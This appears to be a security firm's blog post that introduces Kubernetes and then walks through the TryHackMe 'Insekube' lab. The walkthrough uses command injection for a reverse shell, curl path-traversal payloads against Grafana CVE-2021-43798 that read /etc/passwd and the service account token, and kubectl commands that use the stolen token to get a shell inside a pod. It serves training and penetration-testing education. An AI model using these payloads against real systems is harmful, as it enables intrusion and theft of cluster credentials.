Kubernetes, or K8s, is an open-source container orchestration and management platform. Kubernetes provides a way to manage, deploy, and scale containerized applications in a distributed system environment. Google initially developed it, and is now maintained by the Cloud Native Computing Foundation (CNCF). 
In the context of Kubernetes clusters, containers are arranged in collections referred to as “pods,” capable of including numerous containers that use shared network access via localhost. Kubernetes streamlines the deployment of containers across a range of environments, including public, private, and hybrid clouds, via an abstract infrastructure and a uniform interface. 

![image](https://github.com/Redfox-Secuirty/Kubernetes-101-/assets/173128884/63f38c67-f1a1-4c9f-93aa-8f1c072b45a1)

Kubernetes offers a robust collection of tools to see containerized workloads. The abilities include: 

**1. Scaling:** Kubernetes can automatically adjust the number of pods functioning in response to changes in usage or metrics, guaranteeing that the application can accommodate fluctuations in demand. This feature is known as scaling. 

**2. Load balancing:** Kubernetes has integrated strategies for load balancing that spread the network traffic evenly among the pods, ensuring that the application can manage high amounts of traffic effectively.
 
**3. Self-healing:** Kubernetes can detect and recover from pod failures, ensuring the application stays active and responsive.
 
**4. Storage orchestration:** Kubernetes offers a solution for organizing storage in containerized environments, enabling data to be stored and retrieved across numerous containers and nodes.
 
**5. Configuration Management:** Kubernetes offers a means of managing container configuration, where parameters and settings can be specified in one central location and consistently applied across various environments.
 
**6. Rollouts and rollbacks:** Kubernetes allow for effective management of application updates and rollouts, enabling gradual changes to be made and rolled back if needed. This process ensures smooth and error-free updates for the applications. 

![image](https://github.com/Redfox-Secuirty/Kubernetes-101-/assets/173128884/c6f4c3de-fe40-4b42-b490-2e0e8ca61a29)

Kubernetes is versatile and can be implemented on various cloud platforms such as Google Cloud Platform, Amazon Web Services, and Microsoft Azure. In a distributed system environment, it is preferred for businesses that want to update their application infrastructure and attain enhanced scalability and resilience. 
 
# **Kubernetes (K8s) Cluster Security**
 
A cluster in Kubernetes is defined as a collection of nodes, essentially servers running applications contained in containers. These nodes are managed by the Kubernetes control plane. 

Managing the cluster’s state and various components, such as the API server, etcd (a distributed key-value store), scheduler, controller manager, and kubelet (node agent that communicates with the control plane), falls under the responsibility of the control plane.  
The Kubernetes cluster nodes have the task of executing the application’s containers. To achieve this, each node has a container runtime like Docker or containerd and a kubelet communicating with the control plane.
  
The Kubernetes cluster abstracts the underlying infrastructure and provides a uniform API for managing applications across different environments, such as public clouds, private clouds, and on-premises data centers. This allows developers to focus on writing code and deploying applications without worrying about the underlying infrastructure.
 
## **Securing K8s Clusters**
 
Securing K8s clusters from attackers is crucial because K8s clusters often store sensitive data that attackers can target. Additionally, K8s clusters are critical infrastructure components, and downtime or disruption can have significant consequences. Attackers can exploit vulnerabilities in K8s clusters to launch various cyber threats, such as ransomware, malware, and phishing attacks. Furthermore, organizations must comply with various regulations and industry standards, and securing K8s clusters helps meet these compliance requirements and avoid costly penalties and legal consequences. Therefore, organizations should implement best practices for securing K8s clusters to protect sensitive data, prevent downtime, comply with regulations, and mitigate cyber threats.
 
Protection of sensitive data: K8s clusters often store sensitive data, such as credentials, secrets, and API keys, which attackers can target. Securing K8s clusters prevents unauthorized access to this data, which could lead to data breaches, identity theft, and financial loss.
 
## **Common Attack Vectors in K8s Clusters**
 
There are several common attack vectors that attackers can use to target K8s clusters:
 
> * **Credential theft:** Attackers can use various methods, such as phishing, social engineering, or brute-force attacks, to steal credentials or API keys to gain access to K8s clusters.
 
> * **Container breakouts:** Containers running on K8s clusters can be vulnerable to breakouts, allowing attackers to access the underlying host system and potentially compromise other containers or the entire cluster.
 
> * **Pod-to-pod communication:** Attackers can intercept and manipulate network traffic between pods running on the same K8s cluster, potentially gaining access to sensitive data or compromising the entire cluster.
 
> * **Misconfigured access controls:** Misconfigured or weak access controls can allow attackers to gain unauthorized access to K8s clusters, including sensitive data and system resources. 

> * **Vulnerabilities in K8s components:** K8s components, such as the Kubernetes API server, etcd, or kubelet, may have vulnerabilities that attackers can exploit to gain unauthorized access or launch attacks on the cluster.
 
> * **Supply chain attacks:** Attackers can compromise the software supply chain and inject malicious code into K8s cluster components, leading to potential system compromise or data theft. 

### **K8s Clusters Attacks**
 
To demonstrate the Kubernetes Lab scenario, we will use the following tryhackme room: [Insekube](https://tryhackme.com/room/insekube). 

Using nmap to scan the open ports of the machine.

![image](https://github.com/Redfox-Secuirty/Kubernetes-101-/assets/173128884/c2916556-2289-44b6-912f-c1a872fc4a8e)

After visiting port 80, we encounter a website that takes a host and returns the output of a ping command.
 
So we can execute commands using command injection to get a reverse shell. 

![image](https://github.com/Redfox-Secuirty/Kubernetes-101-/assets/173128884/5fe6aefb-c6b2-4613-989c-0637b8f8a1fa)

![image](https://github.com/Redfox-Secuirty/Kubernetes-101-/assets/173128884/bf37c32e-5f8b-4e34-8091-c7460eac32f2)

The Kubernetes HTTP API is available to manage the cluster, where all of the cluster’s resources can be modified and accessed through this API. The recommended approach for interacting with the API is to use the kubectl CLI. 

Kubectl command-line tool is utilized for administering Kubernetes clusters and handling the deployment, inspection, and management of applications on a Kubernetes cluster. This influential tool can communicate with Kubernetes resources such as services, deployments, pods, etc. 
Some common use cases for kubectl include: 

> * Deploying applications to a Kubernetes cluster
 
> * Scaling up or down the number of replicas of a deployment
 
> * Inspecting the logs of a pod or deployment
 
> * Running commands within a container that is currently in operation inside a pod.
  
> * Developing and maintaining Kubernetes components such as services and volumes.
 
For installing kubectl, we can download using the curl command or from [here](https://kubernetes.io/docs/tasks/tools/install-kubectl-linux/#install-kubectl-binary-with-curl-on-linux): 

`curl -LO https://dl.k8s.io/release/v1.26.0/bin/linux/amd64/kubectl`
 
Then we can transfer the download file to the target machine. For the execution of the binary file, we grant it execution permission:
  
`chmod +x kubectl`

![image](https://github.com/Redfox-Secuirty/Kubernetes-101-/assets/173128884/ec760114-7bb9-44c7-8738-adcc4624c2de)

Using kubectl to check if we have permission to see pods in the cluster, but unfortunately, we don’t.
  
`./kubectl auth can-i create pods`  

![image](https://github.com/Redfox-Secuirty/Kubernetes-101-/assets/173128884/e458dbb3-ef6c-4935-9e8d-75fa0e4904d5)

`./kubectl get secrets`
  
This command lists all the secrets in the Kubernetes cluster. Secrets are Kubernetes objects that store sensitive information, such as API keys, passwords, and certificates. 

You can use the describe command to get more information about a secret. For example, to get more information about a secret named my-secret, you can run: 

`./kubectl describe secret secretflag`
 
However, by default, Kubernetes creates environment variables containing the host and port of the other services running in the cluster. 
Running env, you will see a Grafana service running in the cluster. We use curl to make a request. 

`curl 10.105.120.1:3000 `
`curl 10.105.120.1:3000/login` 

![image](https://github.com/Redfox-Secuirty/Kubernetes-101-/assets/173128884/8f33f315-46aa-4482-a308-a4e7df4420ad)

We landed with the vulnerable Grafana version 8.3.0-beta2; after a Google search for known CVEs for this Grafana version, we got CVE-2021-43798. It is vulnerable to LFI (Local File Inclusion). 

We get the path from the Grafana folder location in the /usr/bin/Grafana and successfully browsing the path, we get the /etc/passwd output. 
Don’t forget to flag –path-as-is to prevent curl from collapsing our payload:
 
`curl --path-as-is 10.105.120.1:3000/public/plugins/alertGroups/../../../../../../../../etc/passwd`

![image](https://github.com/Redfox-Secuirty/Kubernetes-101-/assets/173128884/d0579ad8-e6b8-4f23-b27e-f7960a1e1ee6)

Now we specify the path to Token: /var/run/secrets/kubernetes.io/serviceaccount/token
 
`curl --path-as-is 10.105.120.1:3000/public/plugins/alertGroups/../../../../../../../../var/run/secrets/kubernetes.io/serviceaccount/token`
  
Export the token to the current session we can impersonate to access pods, modify, and create pods.
 
`export TOKEN=eyJhbGciO……………..XnykSDGB0LbuDF0g` 
 
![image](https://github.com/Redfox-Secuirty/Kubernetes-101-/assets/173128884/33e95ed2-c2be-4528-9858-0329edd4380c)

`./kubectl auth can-i create pods --token=$TOKEN `
`./kubectl get pods --token=$TOKEN` 

![image](https://github.com/Redfox-Secuirty/Kubernetes-101-/assets/173128884/f7ede72d-10d5-48dd-be92-0e004aa3ccd6)

Two pods are running. Use kubectl exec to get a shell in the Grafana pod.
 
`./kubectl exec -it grafana-57454c95cb-f9js5 --token=$TOKEN -- /bin/bash` 

![image](https://github.com/Redfox-Secuirty/Kubernetes-101-/assets/173128884/281d14ef-0bbc-41ef-8ae0-2ccbf56a5bbe)

### **TL;DR [Walkthrough](https://youtu.be/VYSh1BRhhXE)**

This blog has covered the basics of Kubernetes Attacks. In the upcoming blogs, we will dive deeper into this space. Stay tuned for more on this.

By partnering with Redfox Security, you’ll get the best security and technical skills to execute a practical and thorough penetration test. Our offensive security experts have years of experience assisting organizations in protecting their digital assets through [Penetration Testing Services](https://redfoxsec.com/services/). To schedule a call with one of our technical specialists, call 1-800-917-0850 now.

[Redfox Security](https://redfoxsec.com/) is a diverse network of expert security consultants with a global mindset and a collaborative culture. We proudly deliver robust security solutions with data-driven, research-based, and manual testing methodologies.

“Join us on our journey of growth and development by signing up for our comprehensive [courses](https://training.redfoxsec.com/).”

